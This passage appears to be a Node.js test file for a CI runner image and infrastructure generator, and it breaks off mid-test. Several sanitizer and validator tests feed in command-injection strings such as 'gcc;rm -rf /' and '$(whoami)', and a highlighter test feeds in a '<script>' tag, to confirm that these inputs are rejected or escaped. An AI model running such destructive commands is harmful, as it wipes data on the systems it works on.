import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import * as catalog from './catalog.js';
import {
  estimateMonthlyCost,
  estimateSizeMb,
  generateCiPipeline,
  generateCommands,
  generateDockerComposeStack,
  generateDockerfile,
  generateKubernetesStack,
  generateStackBlueprint,
  generateStackBundleFiles,
  generateTerraformStack,
  getActiveVersionPins,
  normalizeConfig,
  parseStackSpec,
  resolveComponents,
  resolveImageReference,
  sanitizeAptPackages,
  sanitizeTag,
  sanitizeVersionPin
} from './generator.js';
import { highlightCode } from './highlight.js';
import { generateArchitectureSvg, generateReferenceArchitectureSvg } from './diagram.js';
import { validateConfig } from './validator.js';
import { createZip } from './zip.js';

test('resolveComponents includes required dependencies and preserves catalog order', () => {
  const resolved = resolveComponents(['az-pwsh', 'terraform']);
  assert.ok(resolved.includes('powershell'), 'az-pwsh must pull in powershell');
  assert.ok(resolved.includes('az-pwsh'));
  assert.ok(resolved.includes('terraform'));
  assert.ok(
    resolved.indexOf('powershell') < resolved.indexOf('az-pwsh'),
    'powershell must appear before az-pwsh'
  );
});

test('sanitizeAptPackages keeps valid names and rejects injection payloads', () => {
  const { valid, rejected } = sanitizeAptPackages('make, gcc;rm -rf / ripgrep $(whoami) make');
  assert.deepEqual(valid, ['make', 'ripgrep']);
  assert.deepEqual(rejected, ['gcc;rm', '-rf', '/', '$(whoami)']);
});

test('sanitizeTag strips unsafe characters and falls back to custom', () => {
  assert.equal(sanitizeTag('custom-iac_1.0'), 'custom-iac_1.0');
  assert.equal(sanitizeTag('bad tag;rm -rf /'), 'bad-tag-rm--rf--');
  assert.equal(sanitizeTag('///'), 'custom');
});

test('generateCommands outputs docker_image Terraform variable for all runners', () => {
  for (const runner of ['github-runner', 'gitlab-runner', 'azure-devops-agent']) {
    const cmds = generateCommands({ runner, imageTag: 'v1' });
    assert.match(cmds.tfSnippet, /^# Drop into .+\ndocker_image = "/m);
    assert.doesNotMatch(cmds.tfSnippet, /runner_docker_image/);
  }
});

test('generateDockerfile defaults TARGETARCH=amd64 and enforces least-privilege non-root', () => {
  const df = generateDockerfile({
    runner: 'github-runner',
    nonRoot: true,
    ephemeral: true,
    components: ['docker-cli', 'powershell']
  });
  assert.match(df, /ARG TARGETARCH=amd64/);
  assert.match(df, /USER runner/);
  assert.doesNotMatch(df, /NOPASSWD:ALL/);
  assert.match(df, /--ephemeral/);
  assert.match(df, /libicu-dev/);
  assert.match(df, /kill -TERM "\$\{RUNNER_PID\}"/);
});

test('gitlab-runner Dockerfile avoids exec so cleanup trap runs and handles glrt-* tokens', () => {
  const df = generateDockerfile({ runner: 'gitlab-runner', nonRoot: true });
  assert.doesNotMatch(df, /exec gitlab-runner run/);
  assert.match(df, /gitlab-runner run --config "\$\{CONFIG_FILE\}" --working-directory \/builds &/);
  assert.match(df, /glrt-\*/);
});

test('azure-devops-agent Dockerfile forwards signals and supports --once in ephemeral mode', () => {
  const df = generateDockerfile({ runner: 'azure-devops-agent', ephemeral: true });
  assert.match(df, /\.\/run\.sh --once &/);
  assert.match(df, /kill -TERM "\$\{AGENT_PID\}"/);
});

test('estimateSizeMb scales with selected components and extra apt packages', () => {
  const base = estimateSizeMb({ runner: 'github-runner', components: [] });
  const larger = estimateSizeMb({
    runner: 'github-runner',
    components: ['terraform'],
    extraAptPackages: 'ripgrep fd-find'
  });
  assert.ok(larger > base);
});

test('normalizeConfig falls back safely on invalid inputs', () => {
  const cfg = normalizeConfig({ runner: 'invalid', baseImage: 'invalid', platforms: [] });
  assert.equal(cfg.runner, 'github-runner');
  assert.equal(cfg.baseImage, 'ubuntu:24.04');
  assert.deepEqual(cfg.platforms, ['linux/amd64']);
});

test('gitlab-runner ephemeral mode uses run-single --max-builds 1', () => {
  const df = generateDockerfile({ runner: 'gitlab-runner', ephemeral: true });
  assert.match(df, /gitlab-runner run-single --max-builds 1 --config "\$\{CONFIG_FILE\}" --working-directory \/builds &/);
});

test('devsecops preset resolves checkov python dependency and includes all security scanners', () => {
  const resolved = resolveComponents(catalog.PRESETS.devsecops.components);
  for (const tool of ['trivy', 'gitleaks', 'cosign', 'syft', 'checkov', 'hadolint', 'conftest', 'sops-age', 'python']) {
    assert.ok(resolved.includes(tool), `devsecops preset should include ${tool}`);
  }
  const df = generateDockerfile({ baseImage: 'ubuntu:26.04', components: resolved });
  assert.match(df, /^FROM ubuntu:26\.04$/m);
  assert.match(df, /\/usr\/local\/bin\/gitleaks/);
  assert.match(df, /\/usr\/local\/bin\/cosign/);
  assert.match(df, /\/usr\/local\/bin\/syft/);
  assert.match(df, /\/usr\/local\/bin\/checkov/);
  assert.match(df, /\/usr\/local\/bin\/hadolint/);
  assert.match(df, /\/usr\/local\/bin\/conftest/);
});

test('pinVersions emits deterministic Dockerfile ARG version pins', () => {
  const df = generateDockerfile({
    runner: 'github-runner',
    components: ['kubectl', 'gitleaks', 'cosign', 'syft', 'hadolint', 'conftest', 'sops-age'],
    pinVersions: true
  });
  assert.match(df, /^ARG GITHUB_RUNNER_VERSION=/m);
  assert.match(df, /^ARG KUBECTL_VERSION=/m);
  assert.match(df, /^ARG GITLEAKS_VERSION=/m);
  assert.match(df, /^ARG COSIGN_VERSION=/m);
  assert.match(df, /^ARG SYFT_VERSION=/m);
  assert.match(df, /^ARG HADOLINT_VERSION=/m);
  assert.match(df, /^ARG CONFTEST_VERSION=/m);
  assert.match(df, /^ARG SOPS_VERSION=/m);
});

test('generateTerraformStack outputs accurate variables for all 6 cloud/runner combinations', () => {
  for (const cloud of ['aws', 'azure']) {
    for (const runner of ['github-runner', 'gitlab-runner', 'azure-devops-agent']) {
      const stack = generateTerraformStack({
        runner,
        platforms: ['linux/arm64'],
        infra: {
          cloud,
          tier: 'production',
          useSpot: true,
          privateNetwork: true,
          distributedCache: true,
          centralizedLogging: true,
          runnerMonitoring: true
        }
      });
      assert.equal(stack.directory, `${cloud}/${runner}`);
      assert.match(stack.tfvars, /docker_image = "/);
      assert.match(stack.tfvars, /architecture\s+=\s+"arm64"/);
      assert.match(stack.tfvars, /use_spot_instances = true/);
      assert.match(stack.tfvars, /enable_distributed_cache   = true/);
      assert.match(stack.tfvars, /enable_centralized_logging = true/);
      if (runner === 'azure-devops-agent') {
        assert.match(stack.tfvars, /enable_agent_monitoring\s+=\s+true/);
      } else {
        assert.match(stack.tfvars, /enable_runner_monitoring\s+=\s+true/);
      }
      if (cloud === 'aws') {
        assert.match(stack.tfvars, /aws_region/);
        assert.match(stack.tfvars, /enable_imdsv2               = true/);
        assert.match(stack.tfvars, /create_nat_gateway          = true/);
        assert.match(stack.tfvars, /t4g\.large/);
      } else {
        assert.match(stack.tfvars, /location/);
        assert.match(stack.tfvars, /Standard_D2ps_v5/);
      }
      assert.match(stack.deployCmd, new RegExp(`cd ${cloud}/${runner}`));

      // Cross-check every emitted variable against the real Terraform variables.tf
      const varsUrl = new URL(`../../${cloud}/${runner}/variables.tf`, import.meta.url);
      const varsContent = fs.readFileSync(varsUrl, 'utf8');
      const declared = new Set([...varsContent.matchAll(/^variable\s+"([^"]+)"/gm)].map((m) => m[1]));
      const emitted = [...stack.tfvars.matchAll(/^([a-z0-9_]+)\s*=/gm)].map((m) => m[1]);
      const undeclared = emitted.filter((v) => !declared.has(v));
      assert.deepEqual(
        undeclared,
        [],
        `${cloud}/${runner} emitted undeclared Terraform variables: ${undeclared.join(', ')}`
      );
    }
  }
});

test('estimateMonthlyCost reflects Spot and ARM64 savings', () => {
  const onDemandAmd = estimateMonthlyCost({
    platforms: ['linux/amd64'],
    infra: { cloud: 'aws', tier: 'production', useSpot: false }
  });
  const spotArm = estimateMonthlyCost({
    platforms: ['linux/arm64'],
    infra: { cloud: 'aws', tier: 'production', useSpot: true }
  });
  assert.ok(spotArm.low < onDemandAmd.low, 'Spot ARM64 must be cheaper than On-Demand AMD64');
  assert.equal(spotArm.instanceType, 't4g.large');
});

test('generateCiPipeline outputs build, Trivy scan, Syft SBOM, and Cosign signing for all runners', () => {
  const expectedFiles = {
    'github-runner': '.github/workflows/build-runner-image.yml',
    'gitlab-runner': '.gitlab-ci.yml',
    'azure-devops-agent': 'azure-pipelines.yml'
  };
  for (const [runner, expectedName] of Object.entries(expectedFiles)) {
    const ci = generateCiPipeline({
      runner,
      platforms: ['linux/amd64', 'linux/arm64'],
      imageTag: 'devsecops-v1'
    });
    assert.equal(ci.filename, expectedName);
    assert.match(ci.content, /linux\/amd64,linux\/arm64/);
    assert.match(ci.content, /trivy/i);
    assert.match(ci.content, /syft/i);
    assert.match(ci.content, /cosign sign --yes/);
  }
});

test('generateStackBundleFiles and createZip build a valid PKZIP archive with all 6 files', () => {
  const files = generateStackBundleFiles({
    runner: 'github-runner',
    infra: { cloud: 'aws', tier: 'production' }
  });
  assert.equal(files.length, 6);
  const names = files.map((f) => f.name);
  assert.deepEqual(names, [
    'Dockerfile',
    'aws/github-runner/terraform.tfvars',
    '.github/workflows/build-runner-image.yml',
    'stack-spec.json',
    'environment-architecture.svg',
    'README.md'
  ]);

  const zipBytes = createZip(files);
  assert.ok(zipBytes instanceof Uint8Array);
  // Local file header signature PK\x03\x04
  assert.equal(zipBytes[0], 0x50);
  assert.equal(zipBytes[1], 0x4b);
  assert.equal(zipBytes[2], 0x03);
  assert.equal(zipBytes[3], 0x04);
  // End of central directory signature PK\x05\x06 at tail - 22
  const eocdOffset = zipBytes.length - 22;
  assert.equal(zipBytes[eocdOffset], 0x50);
  assert.equal(zipBytes[eocdOffset + 1], 0x4b);
  assert.equal(zipBytes[eocdOffset + 2], 0x05);
  assert.equal(zipBytes[eocdOffset + 3], 0x06);

  const ascii = new TextDecoder('latin1').decode(zipBytes);
  for (const name of names) {
    assert.ok(ascii.includes(name), `ZIP archive should contain ${name}`);
  }
});

test('highlightCode escapes HTML and emits syntax tokens for all 4 languages', () => {
  const dfHtml = highlightCode('# comment\nFROM ubuntu:24.04\nRUN echo "<script><SCRIPT>" --flag $VAR', 'dockerfile');
  assert.equal(dfHtml.toLowerCase().includes('<script>'), false);
  assert.match(dfHtml, /&lt;script&gt;&lt;SCRIPT&gt;/);
  assert.match(dfHtml, /<span class="hl-comment"># comment<\/span>/);
  assert.match(dfHtml, /<span class="hl-keyword">FROM<\/span>/);
  assert.match(dfHtml, /<span class="hl-var">\$VAR<\/span>/);

  const hclHtml = highlightCode('github_token = "<REPLACE_WITH_GITHUB_TOKEN>" # secret\nuse_spot_instances = true', 'hcl');
  assert.match(hclHtml, /<span class="hl-key">github_token<\/span>/);
  assert.match(hclHtml, /<span class="hl-placeholder">"&lt;REPLACE_WITH_GITHUB_TOKEN&gt;"<\/span>/);
  assert.match(hclHtml, /<span class="hl-bool">true<\/span>/);

  const yamlHtml = highlightCode('name: Build\nimage: ${{ env.REGISTRY }}', 'yaml');
  assert.match(yamlHtml, /<span class="hl-key">name<\/span>/);
  assert.match(yamlHtml, /<span class="hl-var">\$\{\{ env\.REGISTRY \}\}<\/span>/);

  const bashHtml = highlightCode('docker build --platform linux/amd64 -t app:v1 .', 'bash');
  assert.match(bashHtml, /<span class="hl-keyword">docker<\/span>/);
  assert.match(bashHtml, /<span class="hl-flag">--platform<\/span>/);
});

test('validateConfig reports error modes for insecure/risky options and passes hardened config', () => {
  const risky = validateConfig({
    runner: 'github-runner',
    nonRoot: false,
    ephemeral: false,
    pinVersions: false,
    imageTag: 'latest',
    extraAptPackages: 'make;rm -rf /',
    components: ['docker-cli'],
    infra: {
      cloud: 'aws',
      tier: 'production',
      useSpot: true,
      privateNetwork: false,
      centralizedLogging: false
    }
  });
  assert.equal(risky.status, 'error');
  const ids = risky.findings.map((f) => f.id);
  for (const expectedId of ['INPUT-001', 'SEC-001', 'NET-001', 'SEC-002', 'SEC-003', 'SEC-004', 'SEC-005', 'OPS-001', 'OPS-002', 'OPS-003']) {
    assert.ok(ids.includes(expectedId), `Expected finding ${expectedId}`);
  }
  for (const finding of risky.findings) {
    assert.ok(finding.errorMode && finding.errorMode.length > 20, `Finding ${finding.id} must describe errorMode`);
    assert.ok(finding.remediation && finding.remediation.length > 10, `Finding ${finding.id} must include remediation`);
    assert.match(finding.refUrl, /^https:\/\/.+/);
  }

  const hardened = validateConfig({
    runner: 'github-runner',
    nonRoot: true,
    ephemeral: true,
    pinVersions: true,
    imageTag: 'devsecops-v1',
    platforms: ['linux/amd64'],
    components: ['podman', 'trivy'],
    infra: {
      cloud: 'aws',
      tier: 'production',
      useSpot: true,
      privateNetwork: true,
      centralizedLogging: true
    }
  });
  assert.equal(hardened.status, 'pass');
  assert.equal(hardened.counts.error, 0);
  assert.equal(hardened.counts.warning, 0);
  assert.equal(hardened.findings.length, 0);
});

test('every catalog option includes a documented best-practice reference', () => {
  const groups = [
    ['RUNNERS', Object.values(catalog.RUNNERS)],
    ['IMAGE_SOURCES', Object.values(catalog.IMAGE_SOURCES)],
    ['BASE_IMAGES', Object.values(catalog.BASE_IMAGES)],
    ['PLATFORMS', catalog.PLATFORMS],
    ['COMPONENTS', Object.values(catalog.COMPONENTS)],
    ['PRESETS', Object.values(catalog.PRESETS)],
    ['SECURITY_OPTIONS', Object.entries(catalog.SECURITY_OPTIONS).map(([id, bestPractice]) => ({ id, bestPractice }))],
    ['CLOUD_PROVIDERS', Object.values(catalog.CLOUD_PROVIDERS)],
    ['DEPLOYMENT_TARGETS', Object.values(catalog.DEPLOYMENT_TARGETS)],
    ['K8S_CONTAINER_MODES', Object.values(catalog.K8S_CONTAINER_MODES)],
    ['SIZING_TIERS', Object.values(catalog.SIZING_TIERS)],
    ['INFRA_OPTIONS', Object.entries(catalog.INFRA_OPTIONS).map(([id, bestPractice]) => ({ id, bestPractice }))]
  ];

  for (const [groupName, items] of groups) {
    assert.ok(items.length > 0, `${groupName} should not be empty`);
    for (const item of items) {
      const bp = item.bestPractice;
      assert.ok(bp, `Missing bestPractice on ${groupName}:${item.id}`);
      assert.ok(bp.standard && bp.standard.length > 2, `Missing standard on ${groupName}:${item.id}`);
      assert.ok(bp.summary && bp.summary.length > 10, `Missing summary on ${groupName}:${item.id}`);
      assert.ok(bp.refLabel && bp.refLabel.length > 3, `Missing refLabel on ${groupName}:${item.id}`);
      assert.match(bp.refUrl, /^https:\/\/.+/, `Invalid refUrl on ${groupName}:${item.id}`);
    }
  }
});

test('imageSource fok666 integrates sibling repos with zero-build and thin-extension Dockerfiles', () => {
  const prebuilt = resolveImageReference({
    runner: 'github-runner',
    imageSource: 'fok666',
    fok666Profile: 'k8s',
    fok666Registry: 'ghcr',
    components: catalog.PRESETS.k8s.components
  });
  assert.equal(prebuilt.needsBuild, false);
  assert.equal(prebuilt.ref, 'ghcr.io/fok666/github-selfhosted-runner:latest-k8s');

  const prebuiltDf = generateDockerfile({
    runner: 'github-runner',
    imageSource: 'fok666',
    fok666Profile: 'k8s',
    components: catalog.PRESETS.k8s.components
  });
  assert.match(prebuiltDf, /No Custom Build Required/);
  assert.match(prebuiltDf, /^FROM ghcr\.io\/fok666\/github-selfhosted-runner:latest-k8s$/m);

  const extendedDf = generateDockerfile({
    runner: 'gitlab-runner',
    imageSource: 'fok666',
    fok666Profile: 'minimal',
    fok666Registry: 'dockerhub',
    components: ['trivy']
  });
  assert.match(extendedDf, /^FROM fok666\/gitlab-runner:minimal$/m);
  assert.match(extendedDf, /trivy/);
});

test('imageSource vendor supports official GitHub Actions and GitLab Runner images', () => {
  const ghVendor = resolveImageReference({ runner: 'github-runner', imageSource: 'vendor', components: [] });
  assert.equal(ghVendor.needsBuild, false);
  assert.equal(ghVendor.ref, 'ghcr.io/actions/actions-runner:latest');

  const glVendor = resolveImageReference({ runner: 'gitlab-runner', imageSource: 'vendor', components: [] });
  assert.equal(glVendor.needsBuild, false);
  assert.equal(glVendor.ref, 'gitlab/gitlab-runner:alpine');
});

test('generateKubernetesStack outputs ARC, GitLab Helm, and Azure DevOps KEDA scale-to-zero manifests', () => {
  const ghK8s = generateKubernetesStack({
    runner: 'github-runner',
    imageSource: 'vendor',
    components: [],
    infra: { deploymentTarget: 'kubernetes', scaleToZero: true, k8s: { namespace: 'ci', containerMode: 'kubernetes', maxReplicas: 15 } }
  });
  assert.equal(ghK8s.primaryFilename, 'kubernetes/github-runner/values-arc.yaml');
  assert.match(ghK8s.primaryManifest, /minRunners: 0/);
  assert.match(ghK8s.primaryManifest, /maxRunners: 15/);
  assert.match(ghK8s.primaryManifest, /type: "kubernetes"/);
  assert.match(ghK8s.deployCmd, /gha-runner-scale-set/);

  const glK8s = generateKubernetesStack({
    runner: 'gitlab-runner',
    imageSource: 'fok666',
    fok666Profile: 'k8s',
    components: catalog.PRESETS.k8s.components,
    infra: { deploymentTarget: 'kubernetes', scaleToZero: true, distributedCache: true, k8s: { namespace: 'gitlab-ci', containerMode: 'none', maxReplicas: 8 } }
  });
  assert.equal(glK8s.primaryFilename, 'kubernetes/gitlab-runner/values-helm.yaml');
  assert.match(glK8s.primaryManifest, /concurrent: 8/);
  assert.match(glK8s.primaryManifest, /privileged = false/);
  assert.match(glK8s.primaryManifest, /\[runners\.cache\]/);

  const azK8s = generateKubernetesStack({
    runner: 'azure-devops-agent',
    imageSource: 'fok666',
    fok666Profile: 'iac',
    ephemeral: true,
    components: catalog.PRESETS.iac.components,
    infra: { deploymentTarget: 'kubernetes', scaleToZero: true, k8s: { namespace: 'azdo', containerMode: 'none', maxReplicas: 12 } }
  });
  assert.equal(azK8s.primaryFilename, 'kubernetes/azure-devops-agent/keda-scaledjob.yaml');
  assert.match(azK8s.primaryManifest, /kind: ScaledJob/);
  assert.match(azK8s.primaryManifest, /minReplicaCount: 0/);
  assert.match(azK8s.primaryManifest, /maxReplicaCount: 12/);
  assert.match(azK8s.primaryManifest, /type: azure-pipelines/);
});

test('generateDockerComposeStack and generateStackBlueprint emit valid structured outputs', () => {
  const dc = generateDockerComposeStack({
    runner: 'github-runner',
    imageSource: 'fok666',
    fok666Profile: 'iac',
    components: catalog.PRESETS.iac.components
  });
  assert.equal(dc.filename, 'docker-compose.yml');
  assert.match(dc.composeYaml, /ghcr\.io\/fok666\/github-selfhosted-runner:latest-iac/);
  assert.match(dc.hostScriptCmd, /github-selfhosted-runner\/main\/run\.sh/);

  const cfg = normalizeConfig({
    runner: 'azure-devops-agent',
    imageSource: 'fok666',
    fok666Profile: 'k8s',
    ephemeral: true,
    infra: { deploymentTarget: 'kubernetes', scaleToZero: true }
  });
  const report = validateConfig(cfg);
  const bp = generateStackBlueprint(cfg, report);
  const parsed = JSON.parse(bp.json);
  assert.equal(parsed.schemaVersion, '1.0.0');
  assert.equal(parsed.runner.platform, 'azure-devops-agent');
  assert.equal(parsed.deployment.target, 'kubernetes');
  assert.equal(parsed.deployment.scaleToZero, true);
  assert.ok(parsed.safetyGuardrails.length >= 3);
});

test('validateConfig flags Kubernetes DinD and non-ephemeral KEDA error modes', () => {
  const report = validateConfig({
    runner: 'azure-devops-agent',
    ephemeral: false,
    infra: {
      deploymentTarget: 'kubernetes',
      scaleToZero: true,
      k8s: { containerMode: 'dind' }
    }
  });
  const ids = report.findings.map((f) => f.id);
  assert.ok(ids.includes('K8S-001'), 'Expected K8S-001 warning for privileged DinD');
  assert.ok(ids.includes('K8S-002'), 'Expected K8S-002 warning for non-ephemeral KEDA ScaledJob');
});

test('index.html places verification panel below generated code and collapsed by default', () => {
  const html = fs.readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const outputCardPos = html.indexOf('<div class="output-card">');
  const verifyCardPos = html.indexOf('<section class="verify-card"');
  assert.ok(outputCardPos > 0 && verifyCardPos > outputCardPos, 'verify-card must appear below output-card');
  assert.match(html, /<details id="verify-details">/);
  assert.doesNotMatch(html, /<details id="verify-details"[^>]*\bopen\b/);
});

test('generateArchitectureSvg emits Oracle-style layered SVG for all deployment targets and themes', () => {
  const targets = [
    { target: 'aws', expectText: /AWS CLOUD PERIMETER/ },
    { target: 'azure', expectText: /AZURE CLOUD PERIMETER/ },
    { target: 'kubernetes', expectText: /KUBERNETES CLUSTER/ },
    { target: 'docker', expectText: /DOCKER HOST PERIMETER/ }
  ];
  for (const { target, expectText } of targets) {
    for (const theme of ['light', 'dark']) {
      const svg = generateArchitectureSvg(
        {
          runner: 'github-runner',
          imageSource: 'fok666',
          fok666Profile: 'iac',
          infra: { deploymentTarget: target, scaleToZero: true, distributedCache: true }
        },
        { theme }
      );
      assert.match(svg, /^<svg xmlns="http:\/\/www\.w3\.org\/2000\/svg"/);
      assert.match(svg, /<\/svg>\s*$/);
      assert.match(svg, expectText);
      assert.match(svg, /USER TOUCH POINTS/);
      assert.match(svg, /ADJACENT COMPONENTS/);
      assert.match(svg, /LAYER 1 · ORCHESTRATION &amp; AUTOSCALING/);
      assert.match(svg, /LAYER 2 · RUNNER EXECUTION &amp; RUNTIME/);
      assert.match(svg, /BASE · INFRASTRUCTURE FOUNDATION/);
      assert.match(svg, /LEGEND/);
    }
  }
});

test('static reference SVG matches generator output and bundle includes architecture diagram', () => {
  const staticSvg = fs.readFileSync(new URL('../assets/environment-architecture.svg', import.meta.url), 'utf8');
  const expectedSvg = generateReferenceArchitectureSvg({ theme: 'light' });
  assert.equal(staticSvg, expectedSvg, 'docs/assets/environment-architecture.svg should stay in sync with diagram.js');

  const files = generateStackBundleFiles({ runner: 'gitlab-runner', infra: { deploymentTarget: 'kubernetes' } });
  const diagFile = files.find((f) => f.name === 'environment-architecture.svg');
  assert.ok(diagFile, 'Stack bundle zip must include environment-architecture.svg');
  assert.match(diagFile.content, /GitLab Runner/);
});

test('all 7 composable deployment targets generate valid artifacts and architecture SVGs across all runners', () => {
  const targets = [
    { target: 'aws', expectSvg: /AWS CLOUD PERIMETER/ },
    { target: 'aws-ec2', expectSvg: /AWS Single EC2 Host/ },
    { target: 'aws-eks', expectSvg: /AWS EKS/ },
    { target: 'azure', expectSvg: /AZURE CLOUD PERIMETER/ },
    { target: 'azure-aks', expectSvg: /AZURE AKS/ },
    { target: 'kubernetes', expectSvg: /KUBERNETES CLUSTER/ },
    { target: 'docker', expectSvg: /DOCKER HOST PERIMETER/ }
  ];
  for (const runner of ['github-runner', 'gitlab-runner', 'azure-devops-agent']) {
    for (const { target, expectSvg } of targets) {
      const cfg = {
        runner,
        imageSource: 'fok666',
        fok666Profile: 'iac',
        platforms: ['linux/arm64'],
        infra: {
          deploymentTarget: target,
          scaleToZero: true,
          distributedCache: true,
          runnerMonitoring: true
        }
      };
      const files = generateStackBundleFiles(cfg);
      assert.equal(files.length, 6, `${runner}@${target} bundle should contain 6 files`);
      const svg = generateArchitectureSvg(cfg, { theme: 'light' });
      assert.match(svg, expectSvg);
      if (target === 'aws-ec2' || target === 'aws-eks' || target === 'azure-aks') {
        const tf = generateTerraformStack(cfg);
        assert.match(tf.tfvars, /architecture\s+=\s+"arm64"/);
        assert.match(tf.tfvars, new RegExp(`runner_platform\\s+=\\s+"${runner}"`));
        const varsUrl = new URL(`../../${tf.directory}/variables.tf`, import.meta.url);
        const varsContent = fs.readFileSync(varsUrl, 'utf8');
        const declared = new Set([...varsContent.matchAll(/^variable\s+"([^"]+)"/gm)].map((m) => m[1]));
        const emitted = [...tf.tfvars.matchAll(/^([a-z0-9_]+)\s*=/gm)].map((m) => m[1]);
        const undeclared = emitted.filter((v) => !declared.has(v));
        assert.deepEqual(
          undeclared,
          [],
          `${tf.directory} (${runner}) emitted undeclared Terraform variables: ${undeclared.join(', ')}`
        );
      }
    }
  }
});

test('validateConfig blocks incompatible combinations (K8S-003, COMPAT-005..008)', () => {
  const k8sNoneDocker = validateConfig({
    runner: 'github-runner',
    components: ['docker-cli', 'kubelogin'],
    infra: { deploymentTarget: 'aws-eks', k8s: { containerMode: 'none' } }
  });
  const ids1 = k8sNoneDocker.findings.map((f) => f.id);
  assert.ok(ids1.includes('K8S-003'), 'Expected K8S-003 error for docker-cli in K8s/EKS none mode');
  assert.ok(ids1.includes('COMPAT-006'), 'Expected COMPAT-006 warning for kubelogin without kubectl');

  const vendorAzdo = validateConfig({
    runner: 'azure-devops-agent',
    imageSource: 'vendor',
    infra: { deploymentTarget: 'azure-aks' }
  });
  assert.ok(
    vendorAzdo.findings.some((f) => f.id === 'COMPAT-005' && f.severity === 'error'),
    'Expected COMPAT-005 error for official vendor image with azure-devops-agent'
  );

  const singleHostEphemeral = validateConfig({
    runner: 'github-runner',
    nonRoot: true,
    ephemeral: true,
    components: ['docker-cli'],
    infra: { deploymentTarget: 'docker' }
  });
  const ids3 = singleHostEphemeral.findings.map((f) => f.id);
  assert.ok(ids3.includes('COMPAT-007'), 'Expected COMPAT-007 info for single-host ephemeral mode');
  assert.ok(ids3.includes('COMPAT-008'), 'Expected COMPAT-008 info for non-root docker-cli socket GID');
});

test('every validator finding includes a valid controlTarget linked to docs/index.html and COMPAT-004 has a quick fix', () => {
  const html = fs.readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const scenarios = [
    {
      runner: 'github-runner',
      imageSource: 'custom',
      platforms: ['linux/amd64', 'linux/arm64'],
      components: ['docker-cli', 'kubelogin', 'azure-cli'],
      imageTag: 'latest',
      nonRoot: false,
      ephemeral: false,
      pinVersions: false,
      extraAptPackages: 'bad;pkg',
      infra: {
        deploymentTarget: 'aws',
        tier: 'production',
        scaleToZero: true,
        useSpot: true,
        privateNetwork: false,
        distributedCache: false,
        centralizedLogging: false
      }
    },
    {
      runner: 'azure-devops-agent',
      imageSource: 'vendor',
      ephemeral: false,
      components: ['docker-cli'],
      infra: { deploymentTarget: 'aws-eks', k8s: { containerMode: 'none' } }
    },
    {
      runner: 'azure-devops-agent',
      ephemeral: false,
      infra: { deploymentTarget: 'kubernetes', k8s: { containerMode: 'dind' } }
    },
    {
      runner: 'github-runner',
      nonRoot: true,
      ephemeral: true,
      components: ['docker-cli'],
      infra: { deploymentTarget: 'docker' }
    }
  ];

  let sawCompat004 = false;
  for (const cfg of scenarios) {
    const report = validateConfig(cfg);
    for (const f of report.findings) {
      assert.ok(f.controlTarget, `Finding ${f.id} must include controlTarget`);
      assert.ok(f.controlTarget.step && f.controlTarget.label, `Finding ${f.id} controlTarget needs step and label`);
      assert.ok(
        f.controlTarget.elementId || f.controlTarget.componentId,
        `Finding ${f.id} controlTarget needs elementId or componentId`
      );
      if (f.controlTarget.elementId) {
        assert.ok(
          html.includes(`id="${f.controlTarget.elementId}"`),
          `Finding ${f.id} references missing DOM id="${f.controlTarget.elementId}" in docs/index.html`
        );
      }
      if (f.controlTarget.componentId) {
        assert.ok(
          catalog.COMPONENTS[f.controlTarget.componentId],
          `Finding ${f.id} references unknown componentId="${f.controlTarget.componentId}"`
        );
      }
      if (f.id === 'COMPAT-004') {
        sawCompat004 = true;
        assert.equal(f.fixAction, 'useSinglePlatform');
        assert.equal(f.controlTarget.elementId, 'platform-list');
      }
    }
  }
  assert.ok(sawCompat004, 'Expected COMPAT-004 to be exercised');
});


test('generateTerraformStack emits only variables declared in each root variables.tf', () => {
  const combos = [
    { runner: 'github-runner', target: 'aws' },
    { runner: 'gitlab-runner', target: 'aws' },
    { runner: 'azure-devops-agent', target: 'aws' },
    { runner: 'github-runner', target: 'azure' },
    { runner: 'gitlab-runner', target: 'azure' },
    { runner: 'azure-devops-agent', target: 'azure' },
    { runner: 'github-runner', target: 'aws-ec2' },
    { runner: 'gitlab-runner', target: 'aws-ec2' },
    { runner: 'azure-devops-agent', target: 'aws-ec2' },
    { runner: 'github-runner', target: 'aws-eks' },
    { runner: 'gitlab-runner', target: 'aws-eks' },
    { runner: 'azure-devops-agent', target: 'aws-eks' },
    { runner: 'github-runner', target: 'azure-aks' },
    { runner: 'gitlab-runner', target: 'azure-aks' },
    { runner: 'azure-devops-agent', target: 'azure-aks' }
  ];

  for (const { runner, target } of combos) {
    const stack = generateTerraformStack({
      runner,
      infra: {
        deploymentTarget: target,
        tier: 'production',
        useSpot: true,
        privateNetwork: true,
        distributedCache: true,
        centralizedLogging: true,
        runnerMonitoring: true
      }
    });

    const varsPath = new URL(`../../${stack.directory}/variables.tf`, import.meta.url);
    const varsContent = fs.readFileSync(varsPath, 'utf8');
    const declaredVars = new Set(
      [...varsContent.matchAll(/^variable\s+"([^"]+)"/gm)].map((m) => m[1])
    );

    const emittedKeys = [...stack.tfvars.matchAll(/^([a-zA-Z_][a-zA-Z0-9_]*)\s*=/gm)].map((m) => m[1]);
    assert.ok(emittedKeys.length > 0, `Expected tfvars keys for ${stack.directory}`);

    for (const key of emittedKeys) {
      assert.ok(
        declaredVars.has(key),
        `Emitted tfvars key "${key}" is not declared in ${stack.directory}/variables.tf`
      );
    }
  }
});

test('estimateMonthlyCost differentiates deployment targets, NAT Gateway, and EKS control plane', () => {
  const dockerCost = estimateMonthlyCost({ infra: { deploymentTarget: 'docker' } });
  assert.equal(dockerCost.low, 0);
  assert.equal(dockerCost.high, 0);

  const ec2Cost = estimateMonthlyCost({
    infra: { deploymentTarget: 'aws-ec2', tier: 'production', useSpot: true, privateNetwork: false }
  });
  const asgCost = estimateMonthlyCost({
    infra: { deploymentTarget: 'aws', tier: 'production', useSpot: true, privateNetwork: false }
  });
  assert.ok(ec2Cost.low < asgCost.low, 'Single EC2 host should cost less than multi-node ASG');

  const asgPrivateCost = estimateMonthlyCost({
    infra: { deploymentTarget: 'aws', tier: 'production', useSpot: true, privateNetwork: true }
  });
  assert.ok(asgPrivateCost.low > asgCost.low, 'Private AWS ASG should include NAT Gateway cost');

  const eksCost = estimateMonthlyCost({
    infra: { deploymentTarget: 'aws-eks', tier: 'production', useSpot: true, privateNetwork: false, scaleToZero: false }
  });
  const aksCost = estimateMonthlyCost({
